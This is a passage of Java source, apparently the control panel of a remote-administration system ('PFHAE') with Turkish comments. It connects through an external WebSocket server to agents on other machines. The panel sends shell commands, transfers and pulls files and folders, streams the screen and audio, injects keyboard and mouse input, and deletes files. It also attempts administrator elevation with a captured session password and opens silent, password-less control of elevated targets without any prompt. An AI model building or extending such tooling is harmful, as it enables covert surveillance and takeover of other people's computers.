package pfhae;

import java.io.BufferedReader;
import java.io.File;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.WebSocket;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.CompletionStage;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicReference;
import javax.swing.SwingUtilities;

/**
 * PFHAE Arayüz/Panel (App 1) — tester bilgisayarındaki kontrol paneli.
 *
 * - Test bilgisayarları için agent jar üretir (yanına agent.json ile WS adresi yazar).
 * - Birden çok agent'ı listeler; seçilen agent'a komut gönderir.
 * - Özel WS adresleri girilip hatırlanır (panel\ws_history.txt).
 * - Onay (approval) gelmeden hiçbir komut/dosya işlemi göndermez.
 */
public final class PanelMain {

    private String wsUrl;
    private final String id;
    private final PanelUI ui;
    private final AtomicReference<WebSocket> wsRef = new AtomicReference<>();
    private String token = Token.raw();
    private volatile boolean connected = false;
    private volatile boolean control = false;
    // Bağlantı canlılığı + otomatik yeniden bağlanma.
    private volatile long lastRxMs = 0;
    private volatile long wsOpenedAt = 0;
    private volatile boolean userDisconnect = false;
    private volatile boolean reconnectScheduled = false;
    private final Object reconnectLock = new Object();
    private final Path downloads;
    private final Path wsHistoryFile;
    private final List<String> wsHistory = new ArrayList<>();
    private final List<String> agents = new ArrayList<>();
    private String targetAgent = "";
    private String accessPass = "";
    private final Path passFile;
    private volatile Path pendingDownload;
    private volatile String pendingSessionPass = "";
    private volatile PullState pendingPull;

    // Makine kayıt defteri (id -> bilgi; çevrimdışı olanlar da hatırlanır)
    private final Path machinesFile;
    private final Map<String, Machine> machines = new LinkedHashMap<>();

    /** Panelin gördüğü bir makine. */
    public static final class Machine {
        public final String id;
        public volatile String host;
        public volatile String ip;
        public volatile boolean online;
        public volatile long lastSeen;
        public Machine(String id, String host, String ip) {
            this.id = id; this.host = host; this.ip = ip;
        }
    }

    public java.util.Collection<Machine> getMachines() {
        return machines.values();
    }

    // E2E (şifre doğrulama + uç-uca şifreleme)
    private volatile boolean e2eEnabled = true;
    private volatile boolean e2eActive = false;
    private volatile byte[] e2eKey;
    private String e2ePass, e2ePNonce, e2eANonce;
    private long e2eSeq = 0;
    // Hedef agent yönetici (yükseltilmiş) ise panel onay İSTEMİ gösterilmez.
    private volatile boolean targetAdmin = false;
    private volatile boolean rearming = false;
    // Yükseltme sonrası yeni (yönetici) kopyanın listede geri belirmesini bekliyoruz.
    private volatile boolean elevReplacePending = false;
    private volatile boolean lastListHadTarget = false;
    // "Onay İste" (e_hello) yanıt zaman aşımı: hedef sessiz kalırsa kullanıcıya net mesaj.
    private volatile long helloSentAt = 0;
    private volatile boolean helloWaitRunning = false;
    private final Object helloLock = new Object();
    // Panel kapanıp açılınca kayıtlı şifreyle OTOMATİK yeniden onay (bağlantı başına bir kez).
    private volatile boolean autoReapproveTried = false;

    /** Panel tablosundan arayüzden aç/kapat (E2E zorunlu mod). */
    public void setE2eEnabled(boolean on) { e2eEnabled = on; }
    public boolean isE2eEnabled() { return e2eEnabled; }

    public PanelMain(String url, String id) {
        Map<String, String> pc = readPanelConfig();
        this.wsUrl = (url == null || url.isBlank())
                ? (pc.getOrDefault("ws", "ws://webwss.gelistiriyoruz.com/ws"))
                : url.trim();
        this.id = (id == null || id.isBlank()) ? (pc.getOrDefault("id", "P1")) : id.trim();
        this.ui = new PanelUI(this);
        this.downloads = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("downloads");
        this.wsHistoryFile = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("ws_history.txt");
        this.passFile = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("agent_pass.txt");
        this.machinesFile = Paths.get(System.getProperty("user.dir", ".")).resolve("panel").resolve("machines.txt");
        try {
            Files.createDirectories(downloads);
        } catch (Exception ignored) {
        }
        loadWsHistory();
        loadAccessPass();
        loadMachines();
        rememberWs(wsUrl);
    }

    // ---------- erişiciler ----------

    /** Jar/exe yanındaki panel.json yapılandırmasını okur ("ws", "id").
     *  Önce yan-dosya (sidecar) denenir; yoksa jar içine gömülü "panel.json"
     *  kaynağı kullanılır (tek dosyalık exe/jar üretimleri). */
    private static Map<String, String> readPanelConfig() {
        Map<String, String> out = new LinkedHashMap<>();
        try {
            String cp = System.getProperty("java.class.path", "");
            if (!cp.isEmpty()) {
                Path first = Paths.get(cp.split(File.pathSeparator)[0]);
                Path cfg = first.toAbsolutePath().getParent().resolve("panel.json");
                if (Files.exists(cfg)) {
                    out.putAll(Msg.parse(Files.readString(cfg, StandardCharsets.UTF_8)));
                    return out;
                }
            }
        } catch (Exception ignored) {
        }
        try (InputStream in = PanelMain.class.getResourceAsStream("/panel.json")) {
            if (in != null) {
                out.putAll(Msg.parse(new String(in.readAllBytes(), StandardCharsets.UTF_8)));
            }
        } catch (Exception ignored) {
        }
        return out;
    }

    public void append(String line) {
        ui.append(line);
    }

    public void setToken(String t) {
        if (t != null && !t.trim().isEmpty()) token = t.trim();
    }

    public boolean hasControl() {
        return control;
    }

    public boolean isConnected() {
        return connected;
    }

    /** Seçili bir hedef makine var mı (butonların etkinlik koşulu). */
    public boolean hasTargetAgent() {
        return targetAgent != null && !targetAgent.trim().isEmpty();
    }

    public String getWsUrl() {
        return wsUrl;
    }

    public String getPanelId() {
        return id;
    }

    public List<String> getWsHistory() {
        return wsHistory;
    }

    public void setWsUrl(String url) {
        if (url != null && !url.isBlank()) {
            wsUrl = url.trim();
            rememberWs(wsUrl);
        }
    }

    public List<String> getAgents() {
        return agents;
    }

    public String getAccessPass() {
        return accessPass;
    }

    public void setAccessPass(String pass) {
        accessPass = pass == null ? "" : pass;
        saveAccessPass();
    }

    private void loadAccessPass() {
        accessPass = CryptoUtil.readSecret(passFile);
    }

    private void saveAccessPass() {
        CryptoUtil.writeSecret(passFile, accessPass);
    }

    // ---------- makine kayıt defteri (id|host|ip|unix-epoch) ----------

    private void loadMachines() {
        try {
            if (!Files.exists(machinesFile)) return;
            for (String line : Files.readAllLines(machinesFile, StandardCharsets.UTF_8)) {
                if (line.isBlank()) continue;
                String[] p = line.split("\\|", -1);
                if (p.length < 3) continue;
                Machine mc = new Machine(p[0], p[1], p[2]);
                if (p.length >= 4) mc.lastSeen = Long.parseLong(p[3]);
                mc.online = false;
                machines.putIfAbsent(mc.id, mc);
            }
        } catch (Exception ignored) {
        }
    }

    private void saveMachines() {
        try {
            StringBuilder sb = new StringBuilder();
            for (Machine mc : machines.values()) {
                sb.append(mc.id).append('|').append(mc.host).append('|').append(mc.ip)
                        .append('|').append(mc.lastSeen).append('\n');
            }
            Files.writeString(machinesFile, sb.toString(), StandardCharsets.UTF_8);
        } catch (Exception ignored) {
        }
    }

    public void setTargetAgent(String id) {
        targetAgent = id == null ? "" : id.trim();
        if (!targetAgent.isEmpty()) {
            ui.append("Hedef agent: " + targetAgent);
        }
    }

    /** Sunucudan güncel agent listesini yeniden ister. */
    public void refreshAgents() {
        if (!connected) {
            ui.append("Önce sunucuya bağlan.");
            return;
        }
        wsRef.get().sendText(Msg.object("type", "list_agents", "ver", 1,
                "from", "panel", "to", "server"), true);
    }

    /** Faz 3 — sunucu istatistiğini yeniden ister. */
    public void requestServerInfo() {
        if (!connected) {
            append("Önce sunucuya bağlan.");
            return;
        }
        try {
            wsRef.get().sendText(Msg.object("type", "server_info", "ver", 1,
                    "from", "panel", "to", "server"), true);
        } catch (Exception ignored) {
        }
    }

    /** Faz 3 — yeni bir Node WS sunucusunu (bu makinede) başlatmayı dener. */
    public void startNewServer(String name, int port, boolean tls) {
        new Thread(() -> {
            try {
                Path root = Paths.get(System.getProperty("user.dir", ".")).resolve("server");
                Path script = root.resolve("server.mjs");
                File dir = root.toFile();
                java.util.List<String> cmd = new java.util.ArrayList<>();
                cmd.add("node");
                cmd.add(script.getFileName().toString());
                cmd.add(String.valueOf(port));
                cmd.add(name == null || name.isBlank() ? "PFHAE" : name.trim());
                ProcessBuilder pb = new ProcessBuilder(cmd);
                pb.directory(dir);
                if (!tls) pb.environment().put("PFHAE_TLS", "0");
                pb.redirectErrorStream(true).redirectOutput(new File(root.resolve("server_"+port+".log").toString()));
                Process p = pb.start();
                append("Yeni sunucu başlatıldı (deneme): node " + script.getFileName()
                        + " " + port + " " + name + (tls ? " [wss]" : " [ws]"));
                p.getOutputStream().close();
                // Birkaç saniye sonra okunabilirlik kontrolü: process çıkarsa hata ekrana
                Thread.sleep(1500);
                if (!p.isAlive()) {
                    int code = p.exitValue();
                    append("Sunucu kurulamadı (exit " + code + ") — node yüklü mü? "
                            + "Log: server\\server_" + port + ".log");
                }
            } catch (Exception ex) {
                append("Yeni sunucu başlatılamadı: " + ex.getMessage());
            }
        }).start();
    }

    /** Gönderimlerde kullanılacak hedef (seçili yoksa varsayılan "agent"). */
    private String toAgent() {
        return targetAgent.isEmpty() ? "agent" : targetAgent;
    }

    // ---------- WS geçmişi ----------

    private void rememberWs(String url) {
        if (url == null || url.isBlank()) return;
        if (!wsHistory.contains(url)) {
            wsHistory.add(0, url);
            if (wsHistory.size() > 8) wsHistory.remove(wsHistory.size() - 1);
        }
        saveWsHistory();
    }

    private void loadWsHistory() {
        try {
            if (Files.exists(wsHistoryFile)) {
                String raw = CryptoUtil.decode(Files.readString(wsHistoryFile, StandardCharsets.UTF_8));
                for (String line : raw.split("\r?\n")) {
                    if (!line.isBlank()) wsHistory.add(line.trim());
                }
            }
        } catch (Exception ignored) {
        }
    }

    private void saveWsHistory() {
        try {
            Files.writeString(wsHistoryFile, CryptoUtil.encode(String.join("\n", wsHistory)),
                    StandardCharsets.UTF_8);
        } catch (Exception ignored) {
        }
    }

    // ---------- bağlantı ----------

    public void connect() {
        userDisconnect = false;
        String eff = wsUrl;
        if (wsUrl.startsWith("http://")) eff = "ws://" + wsUrl.substring(7);
        else if (wsUrl.startsWith("https://")) eff = "wss://" + wsUrl.substring(8);
        ui.append("Sunucuya bağlanılıyor: " + eff);
        try {
            HttpClient.Builder hb = HttpClient.newBuilder();
            if (WssTrust.isLocalWss(eff)) {
                hb.sslContext(WssTrust.context());
                ui.append("wss şifreli (pinned sertifika) kullanılıyor.");
            }
            HttpClient client = hb.build();
            Listener listener = new Listener();
            WebSocket ws = client.newWebSocketBuilder()
                    .buildAsync(URI.create(eff), listener)
                    .join();
            wsRef.set(ws);
            wsOpenedAt = System.currentTimeMillis();
            lastRxMs = System.currentTimeMillis();
        } catch (Throwable e) {
            ui.append("Bağlantı kurulamadı: " + e.getMessage());
            ui.setConnectionState(false);
            scheduleReconnect();
        }
    }

    /** Bağlantı koparsa geri çekmeli (backoff) otomatik yeniden dener — tek döngü. */
    private void scheduleReconnect() {
        if (userDisconnect) return;
        synchronized (reconnectLock) {
            if (reconnectScheduled) return;
            reconnectScheduled = true;
        }
        new Thread(() -> {
            int delay = 3000;
            try {
                while (!userDisconnect && wsRef.get() == null && !connected) {
                    try {
                        Thread.sleep(delay);
                    } catch (InterruptedException ignored) {
                        break;
                    }
                    if (userDisconnect || wsRef.get() != null || connected) break;
                    ui.append("Yeniden bağlanılıyor (" + (delay / 1000) + " sn sonra)...");
                    connect();
                    delay = Math.min(delay * 2, 60000);
                }
            } finally {
                synchronized (reconnectLock) {
                    reconnectScheduled = false;
                }
            }
        }, "panel-reconnect").start();
    }

    /** Sağlıklı ama sessiz bağlantıları koparmayız. Ölü soket, karşı tarafın
     *  yanıt verememesiyle değil GÖNDERİMİN hata üretmesiyle anlaşılır. Bunun
     *  için 25 sn'de bir hafif "keepalive" göndeririz; soket ölüyse gönderim
     *  onError/onClose tetikler ve yeniden bağlanırız. */
    private void startKeepalive() {
        Thread k = new Thread(() -> {
            while (true) {
                try {
                    Thread.sleep(25000);
                } catch (InterruptedException e) {
                    return;
                }
                if (connected) {
                    try {
                        WebSocket w = wsRef.get();
                        if (w != null) w.sendText(Msg.object("type", "keepalive", "from", "panel"), true);
                    } catch (Exception ignored) {
                    }
                }
            }
        }, "panel-keepalive");
        k.setDaemon(true);
        k.start();
    }

    /** El sıkışma koruması: TCP açıldı ama 20 sn içinde handshake_ok gelmediyse
     *  bağlantı takılmış demektir — kapatıp yeniden deniyoruz. */
    private void startConnectionGuard() {
        Thread g = new Thread(() -> {
            while (true) {
                try {
                    Thread.sleep(10000);
                } catch (InterruptedException e) {
                    return;
                }
                if (wsRef.get() != null && !connected && wsOpenedAt != 0
                        && System.currentTimeMillis() - wsOpenedAt > 20000) {
                    ui.append("Sunucu el sıkışmayı tamamlamadı — bağlantı yenileniyor...");
                    wsOpenedAt = 0;
                    try {
                        WebSocket w = wsRef.get();
                        if (w != null) w.abort();
                    } catch (Exception ignored) {
                    }
                }
            }
        }, "panel-wsguard");
        g.setDaemon(true);
        g.start();
    }
    // ---------- komut/dosya gönderimi (hedef: seçili agent) ----------

    public void requestApproval() {
        if (!connected) {
            ui.append("Önce sunucuya bağlan.");
            return;
        }
        if (!hasTargetAgent()) {
            ui.append("Hedef makine seçilmedi — önce Makineler listesinden bir agent seçin.");
            return;
        }
        // Manuel istek sonrası kayıtlı şifre doğrulanınca, gelecek bağlantılarda oto-onay tekrar çalışsın.
        autoReapproveTried = false;
        if (rearming) {
            ui.append("Yükseltilmiş hedef aranıyor — otomatik bağlantı bekleniyor. Birkaç saniye sonra tekrar deneyin.");
            return;
        }
        // Önce hedefin durumunu öğren (yönetici mi?): cevaba göre istemsiz/
        // istemli akış seçilir. Hedef yönetici ise panel HİÇBİR ŞEY sormaz.
        pendingSessionPass = "";
        e2ePass = null;
        targetAdmin = false;
        e2ePNonce = E2E.nonce();
        e2eANonce = "";
        wsRef.get().sendText(Msg.object("type", "e_hello", "ver", 1,
                "from", "panel", "to", toAgent(), "pnonce", e2ePNonce), true);
        ui.append("E2E görüşmesi başlatıldı (hedef yönetici durumu öğreniliyor)...");
        helloSentAt = System.currentTimeMillis();
        startHelloTimeout();
    }

    /** Panel kapanıp açılınca kayıtlı erişim şifresi varsa ve hedef makine
     *  listede ise onayı sessizce yeniden kurar — kullanıcı şifreyi tekrar
     *  yazmak zorunda kalmaz. Bağlantı başına yalnızca bir kez denenir. */
    private void maybeAutoReapprove() {
        if (!connected || control || rearming || autoReapproveTried) return;
        if (!hasTargetAgent()) return;
        if (accessPass == null || accessPass.isEmpty()) return;
        autoReapproveTried = true;
        pendingSessionPass = "";
        e2ePass = accessPass;
        targetAdmin = false;
        e2ePNonce = E2E.nonce();
        e2eANonce = "";
        try {
            wsRef.get().sendText(Msg.object("type", "e_hello", "ver", 1,
                    "from", "panel", "to", toAgent(), "pnonce", e2ePNonce), true);
            ui.append("Kayıtlı şifreyle otomatik onay isteniyor...");
        } catch (Exception e) {
            ui.append("Otomatik onay gönderilemedi: " + e.getMessage());
        }
        helloSentAt = System.currentTimeMillis();
        startHelloTimeout();
    }

    /** e_hello yanıtı 15 sn'de gelmezse kullanıcıyı uyarır (hedef çevrimdışı/boş cevap). */
    private void startHelloTimeout() {
        synchronized (helloLock) {
            if (helloWaitRunning) return;
            helloWaitRunning = true;
        }
        new Thread(() -> {
            try {
                Thread.sleep(15000);
            } catch (InterruptedException ignored) {
            } finally {
                synchronized (helloLock) {
                    helloWaitRunning = false;
                }
            }
            if (helloSentAt != 0 && System.currentTimeMillis() - helloSentAt >= 15000) {
                helloSentAt = 0;
                ui.append("Hedef yanıt vermedi — agent çevrimiçi mi? Makineler listesini"
                        + " kontrol edin; listedeyse 'Onay İste' ile tekrar deneyin.");
            }
        }, "hello-timeout").start();
    }

    private void startE2eAuth(String pass) {
        e2ePass = pass == null ? "" : pass;
        String anonce = e2eANonce;
        if (anonce.isEmpty()) return;
        byte[] key = E2E.deriveKey(e2ePass, e2ePNonce, anonce);
        String proof = E2E.proof(key, "panel", e2ePNonce, anonce);
        sendAgentPlain(Msg.object("type", "e_auth", "ver", 1,
                "from", "panel", "to", toAgent(),
                "pnonce", e2ePNonce, "proof", proof));
        ui.append("E2E kanıtı gönderildi, onay bekleniyor...");
    }

    private void handleE2eHelloR(Map<String, String> m) {
        helloSentAt = 0;
        String anonce = Msg.get(m, "anonce", "");
        if (anonce.isEmpty()) return;
        targetAdmin = "true".equals(Msg.get(m, "admin", "false"));
        e2eANonce = anonce;
        if (targetAdmin) {
            // Yönetici hedef: şifre istem YOK — boş şifre yoluyla sessiz onay.
            ui.append("Hedef yönetici (yükseltilmiş) — onay istemsiz açılıyor.");
            pendingSessionPass = "";
            startE2eAuth("");
            return;
        }
        if (rearming) {
            // Yükseltme devranişi: yeni (yükseltilmiş) kopya henüz kaydolmamış olabilir.
            return;
        }
        if (e2ePass != null) {
            startE2eAuth(e2ePass);
            return;
        }
        // Hedef yönetici değil: erişim şifresi + opsiyonel oturum şifresi iste.
        String[] pw = promptApprovalSafe(accessPass);
        if (pw == null) {
            ui.append("Onay iptal edildi.");
            pendingSessionPass = "";
            return;
        }
        String pass = pw[0];
        String sessionPass = pw[1];
        if (pass.isEmpty()) {
            ui.append("Şifre boş — onay isteği gönderilmedi.");
            pendingSessionPass = "";
            return;
        }
        pendingSessionPass = sessionPass;
        startE2eAuth(pass);
    }

    /** promptApproval'ı EDT üzerinde çalıştırır (WS dinleme iş parçacığından güvenli). */
    private String[] promptApprovalSafe(final String prefill) {
        final String[][] out = new String[2][];
        final boolean[] done = new boolean[1];
        try {
            SwingUtilities.invokeAndWait(() -> {
                out[0] = ui.promptApproval(prefill);
                done[0] = true;
            });
        } catch (Exception e) {
            ui.append("Onay penceresi açılamadı: " + e.getMessage());
            return null;
        }
        if (!done[0]) return null;
        return out[0];
    }

    /** Panel->agent uygulama mesajı: E2E aktifse şifrelenip "e_app" sarmalına dönüşür. */
    private void sendAgent(String innerText) {
        if (e2eActive && e2eKey != null) {
            wsRef.get().sendText(Msg.object("type", "e_app", "ver", 1,
                    "from", "panel", "to", toAgent(),
                    "seq", e2eSeq++, "data", E2E.encrypt(e2eKey, innerText)), true);
        } else {
            sendAgentPlain(innerText);
        }
    }

    private void sendAgentPlain(String text) {
        wsRef.get().sendText(text, true);
    }

    private void onE2eAuthOk(Map<String, String> m) {
        boolean approved = "true".equals(Msg.get(m, "approved", ""));
        if (approved && e2eKey == null && e2ePass != null) {
            byte[] key = E2E.deriveKey(e2ePass, e2ePNonce, e2eANonce);
            String got = Msg.get(m, "proof", "");
            String expect = E2E.proof(key, "agent", e2ePNonce, e2eANonce);
            if (constantEquals(expect, got)) {
                e2eKey = key;
                e2eActive = true;
                control = true;
                rearming = false;
                elevReplacePending = false;
                boolean wasElevated = targetAdmin;
                targetAdmin = false;
                ui.append(wasElevated
                        ? "Yükseltilmiş ajana erişim yeniden kuruldu — kontrol AÇIK (uçtan uca şifreli)."
                        : "E2E doğrulandı — tam kontrol AÇIK (bağlantı uçtan uca şifreli).");
                if (wasElevated) return;
                if (!e2ePass.isEmpty()) setAccessPass(e2ePass);
                if (pendingSessionPass != null && !pendingSessionPass.isEmpty()) {
                    String sp = pendingSessionPass;
                    pendingSessionPass = "";
                    sendAgent(Msg.object("type", "admin_elevate", "ver", 1,
                            "from", "panel", "to", toAgent(), "pass", sp));
                    ui.append("Yönetici yükseltme deneniyor (oturum şifresi ile)...");
                }
                return;
            }
        }
        control = false;
        // Kayıtlı şifre reddedildiyse otomatik denemeyi durdur, kullanıcıya net mesaj ver.
        autoReapproveTried = true;
        ui.append("E2E onayı başarısız — kontrol kapalı. 'Onay İste' ile şifreyi yeniden girin.");
    }

    private boolean constantEquals(String a, String b) {
        if (a == null || b == null || a.length() != b.length()) return false;
        int r = 0;
        for (int i = 0; i < a.length(); i++) r |= a.charAt(i) ^ b.charAt(i);
        return r == 0;
    }

    /** Yükseltme başarılı olunca eski bağlantı ölür; yeni (yönetici) kopya ile
     *  E2E görüşmesini otomatik yeniden kurar — panel kapatılıp açılmadan devam eder.
     *
     *  İdswap testiyle kanıtlandı: yeni kopya kaydolsa bile e_hello bir süre ESKİ
     *  kopyaya gidebilir (sunucu session'ı yenilemeden önceki yarış). Bu yüzden
     *  admin=true gelene kadar her turda "sıfır" bir görüşme denenir; eski kopya
     *  yanıt verirse (admin=false) sessizce yeni pnonce ile denemeye devam edilir. */
    private void reArmAfterElevation() {
        elevReplacePending = true;
        lastListHadTarget = false;
        new Thread(() -> {
            rearming = true;
            control = false;
            ui.append("Yükseltilmiş hedef aranıyor (kontrol geçici kapalı)...");
            try {
                Thread.sleep(1000);
                for (int i = 0; i < 40 && !e2eActive; i++) {
                    if (!connected) return;
                    rearming = true;
                    targetAdmin = true;
                    pendingSessionPass = "";
                    e2ePass = "";
                    e2eKey = null;
                    e2eActive = false;
                    e2ePNonce = E2E.nonce();
                    e2eANonce = "";
                    if (i == 0 || i % 3 == 2) {
                        ui.append("Sıfır bağlantı deneniyor (" + (i + 1) + "/40)...");
                    }
                    wsRef.get().sendText(Msg.object("type", "e_hello", "ver", 1,
                            "from", "panel", "to", toAgent(), "pnonce", e2ePNonce), true);
                    for (int w = 0; w < 6 && !e2eActive; w++) Thread.sleep(150);
                }
            } catch (InterruptedException ignored) {
            } finally {
                rearming = false;
                elevReplacePending = false;
            }
            if (!e2eActive) {
                ui.append("Yükseltilmiş ajana otomatik erişim kurulamadı — 'Kontrol' ile yeniden onaylayın.");
            }
        }, "pfhae-rearm").start();
    }

    public void sendCmd(String cmd) {
        if (!gate()) return;
        if (cmd == null || cmd.isBlank()) return;
        sendAgent(Msg.object(
                "type", "cmd", "ver", 1,
                "from", "panel", "to", toAgent(), "cmd", cmd));
        ui.append("komut> " + cmd);
    }

    public long sendFile(File file, String dest) {
        if (!gate()) return -1;
        try {
            byte[] data = Files.readAllBytes(file.toPath());
            if (data.length > 20 * 1024 * 1024) {
                ui.append("Dosya 20MB sınırının üstünde.");
                return -1;
            }
            sendAgent(Msg.object(
                    "type", "file_put", "ver", 1,
                    "from", "panel", "to", toAgent(),
                    "name", file.getName(),
                    "dest", dest == null ? "" : dest,
                    "data", Base64.getEncoder().encodeToString(data)));
            ui.append("Dosya gönderiliyor: " + file.getName() + " -> " + (dest != null ? dest : "sandbox")
                    + " (" + data.length + " bayt)");
            return data.length;
        } catch (Exception e) {
            ui.append("Dosya okunamadı: " + e.getMessage());
            return -1;
        }
    }

    public void requestFile(String name) {
        requestFileTo(name, null);
    }

    /** Dosya iste; alınınca son şu hedeflere yazılır. localDest null ise downloads klasörü. */
    public void requestFileTo(String name, Path localDest) {
        if (!gate()) return;
        pendingDownload = (localDest == null) ? null : localDest.toAbsolutePath();
        sendAgent(Msg.object(
                "type", "file_get", "ver", 1,
                "from", "panel", "to", toAgent(), "name", name));
        ui.append("Dosya isteniyor: " + name
                + (pendingDownload == null ? " (downloads)" : " -> " + pendingDownload));
    }

    // ---------- uzak dosya çekme (tam yol; klasör zip — parçalı) ----------

    /** Fs gezgininden tam yol çek: dosya veya klasör (zip). */
    public void requestFsPull(String full, Path dest, boolean isDir) {
        if (!gate()) return;
        pendingPull = new PullState(full,
                dest == null ? null : dest.toAbsolutePath());
        sendAgent(Msg.object("type", "file_pull", "ver", 1,
                "from", "panel", "to", toAgent(), "name", full));
        ui.append("Çekiliyor: " + full + (isDir ? " (klasör -> zip)" : ""));
    }

    private static final class PullState {
        final String name;
        Path dest;
        int total;
        int count;
        int received;
        byte[] buf;

        PullState(String name, Path dest) {
            this.name = name;
            this.dest = dest;
        }
    }

    private void onPullAck(Map<String, String> m) {
        if (!"true".equals(Msg.get(m, "ok", "false"))) {
            pendingPull = null;
            ui.append("Çekme başarısız: " + Msg.get(m, "error", "?"));
            return;
        }
        if (pendingPull == null) return;
        int total = parseInt(Msg.get(m, "total", "0"), 0);
        if (total < 0 || total > 80 * 1024 * 1024) {
            pendingPull = null;
            ui.append("Çekme boyutu geçersiz — iptal.");
            return;
        }
        PullState ps = pendingPull;
        ps.total = total;
        ps.buf = new byte[total];
        ps.received = 0;
        ps.count = 0;
        Path target = ps.dest;
        if (target == null) {
            String leaf = Msg.get(m, "leaf", new File(ps.name).getName());
            target = downloads.resolve(leaf);
            ps.dest = target;
        }
    }

    private void onPullChunk(Map<String, String> m) {
        if (pendingPull == null || pendingPull.buf == null) return;
        PullState ps = pendingPull;
        int idx = parseInt(Msg.get(m, "idx", "-1"), -1);
        int count = parseInt(Msg.get(m, "count", "0"), 0);
        if (idx < 0 || count <= 0) return;
        byte[] data;
        try {
            data = Base64.getDecoder().decode(Msg.get(m, "data", ""));
        } catch (Exception e) {
            pendingPull = null;
            ui.append("Çekme bozuldu (veri çözülemedi): " + e.getMessage());
            return;
        }
        long chunk = (long) Math.ceil((double) ps.total / count);
        int off = (int) (idx * chunk);
        if (off + data.length > ps.buf.length) return;
        System.arraycopy(data, 0, ps.buf, off, data.length);
        ps.received++;
        ps.count = Math.max(ps.count, count);
        if (ps.received >= ps.count) {
            Path target = ps.dest != null ? ps.dest : downloads.resolve("pulled.bin");
            try {
                Files.write(target, ps.buf);
                ui.append("Alınan nesne kaydedildi: " + target.toAbsolutePath()
                        + " (" + ps.buf.length + " bayt)");
            } catch (Exception e) {
                ui.append("Kaydedilemedi: " + target.toAbsolutePath() + " — " + e.getMessage());
            }
            pendingPull = null;
        }
    }

    // ---------- Faz 3: fare / klavye / ekran ----------

    public void getScreen() {
        if (!gate()) return;
        ui.append("Ekran isteniyor...");
        sendAgent(Msg.object("type", "screen_get", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void mouseMove(int x, int y) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_move", "ver", 1,
                "from", "panel", "to", toAgent(), "x", x, "y", y));
    }

    public void mouseClick(String button, boolean dbl) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_click", "ver", 1,
                "from", "panel", "to", toAgent(), "button", button, "double", dbl));
        ui.append("fare tıklama: " + button + (dbl ? " (çift)" : ""));
    }

    public void mouseWheel(int amount) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "mouse_wheel", "ver", 1,
                "from", "panel", "to", toAgent(), "amount", amount));
    }

    public void keyType(String text) {
        if (!gate() || text == null || text.isEmpty()) return;
        sendAgent(Msg.object("type", "key_type", "ver", 1,
                "from", "panel", "to", toAgent(), "text", text));
        ui.append("yazma: " + text);
    }

    public void keyPress(String key) {
        if (!gate() || key == null || key.isEmpty()) return;
        sendAgent(Msg.object("type", "key_press", "ver", 1,
                "from", "panel", "to", toAgent(), "key", key));
    }

    // ---------- canlı yayın (ayrı pencere) ----------

    public void startLive() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "live_start", "ver", 1,
                "from", "panel", "to", toAgent(),
                "fps", 24, "maxW", 1920, "quality", 0.6));
        ui.openLiveWindow(toAgent());
        ui.append("Canlı yayın başlatılıyor (24fps, 1080p)...");
    }

    public void stopLive() {
        if (!connected) return;
        sendAgent(Msg.object("type", "live_stop", "ver", 1,
                "from", "panel", "to", toAgent()));
        ui.closeLiveWindow();
        ui.append("Canlı yayın durduruldu.");
    }

    public void showLiveFrame(String base64, int sw, int sh, boolean blank, boolean headless) {
        ui.showLiveFrame(base64, sw, sh, blank, headless);
    }

    public void requestMonitors() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "monitor_list", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void setMonitor(String monitor) {
        if (!gate() || monitor == null || monitor.isEmpty()) return;
        sendAgent(Msg.object("type", "monitor_set", "ver", 1,
                "from", "panel", "to", toAgent(), "monitor", monitor));
    }

    public void audioToggle(boolean on) {
        if (!gate()) return;
        sendAgent(Msg.object("type", on ? "audio_start" : "audio_stop", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void adjustLive(int fps, int maxW, float quality) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "live_adjust", "ver", 1,
                "from", "panel", "to", toAgent(),
                "fps", fps, "maxW", maxW, "quality", quality));
    }

    // ---------- piyano / MIDI ----------

    public void pianoWindow() {
        ui.openPianoWindow();
    }

    public void pianoNote(int note, int velocity, boolean on) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "piano_note", "ver", 1,
                "from", "panel", "to", toAgent(), "note", note, "vel", velocity, "on", on));
    }

    public void playMidi(File file) {
        if (!gate()) return;
        try {
            byte[] data = Files.readAllBytes(file.toPath());
            sendAgent(Msg.object("type", "midi_play", "ver", 1,
                    "from", "panel", "to", toAgent(),
                    "name", file.getName(),
                    "data", Base64.getEncoder().encodeToString(data)));
            ui.append("MIDI gönderiliyor ve çalınıyor: " + file.getName());
        } catch (Exception e) {
            ui.append("MIDI okunamadı: " + e.getMessage());
        }
    }

    public void stopMidi() {
        if (!connected) return;
        sendAgent(Msg.object("type", "midi_stop", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    // ---------- uzaktan yönetim: fs / görev / aygıt / kamera ----------

    public void requestFsRoot() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_root", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestFsPlaces() {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_places", "ver", 1,
                "from", "panel", "to", toAgent()));
    }

    public void requestFs(String path) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_list", "ver", 1,
                "from", "panel", "to", toAgent(), "path", path));
    }

    public void requestFsDelete(String path) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_delete", "ver", 1,
                "from", "panel", "to", toAgent(), "path", path));
    }

    public void requestFsMkdir(String path) {
        if (!gate()) return;
        sendAgent(Msg.object("type", "fs_mkdir", "ver", 1,
